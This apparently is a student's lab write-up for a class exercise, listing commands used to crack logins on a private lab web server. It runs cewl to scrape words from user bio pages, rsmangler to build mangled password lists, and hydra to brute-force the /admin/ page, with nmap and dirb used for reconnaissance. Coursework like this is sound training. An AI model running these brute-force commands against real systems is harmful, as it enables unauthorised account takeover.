# Running Cewl commands
* sudo cewl -d 1 https://10.0.5.21/bios/samwise | egrep '^[A-Z]' >> samwise_short.txt
* sudo cewl -d 1 https://10.0.5.21/bios/pippin | egrep '^[A-Z]' >> pippin_short.txt
* sudo cewl -d 1 https://10.0.5.21/bios/bilbo| egrep '^[A-Z]' >> bilbo_short.txt
* sudo cewl -d 1 https://10.0.5.21/bios/frodo | egrep '^[A-Z]' >> frodo_short.txt

# Running rsmangler commands
* rsmangler --file samwise_short.txt -x 12 -m 9  -l -s -e -i -p -u  -a --output samwise_mangled.txt
* rsmangler --file pippin_short.txt -x 12 -m 9  -l -s -e -i -p -u  -a --output pippin_mangled.txt
* rsmangler --file bilbo_short.txt -x 12 -m 9  -l -s -e -i -p -u  -a --output bilbo_mangled.txt
* rsmangler --file frodo_short.txt -x 12 -m 9  -l -s -e -i -p -u  -a --output frodo_mangled.txt

#  Lastly running the commands to show the login and password info.
* sudo hydra -l pippin -P pippin_mangled.txt -s 80 -f 10.0.5.21 http-get "/admin/"
* sudo hydra -l frodo -P frodo_mangled.txt -s 80 -f 10.0.5.21 http-get "/admin/"
* sudo hydra -l samwise -P samwise_mangled.txt -s 80 -f 10.0.5.21 http-get "/admin/"
* sudo hydra -l bilbo -P bilbo_mangled.txt -s 80 -f 10.0.5.21 http-get "/admin/"

* For deliverable 2 it was just running an nmap -sV 10.0.5.21
* For deliverable 3 it was using something called dirb and the command used in that was jst dirb http://10.0.5.21 -r
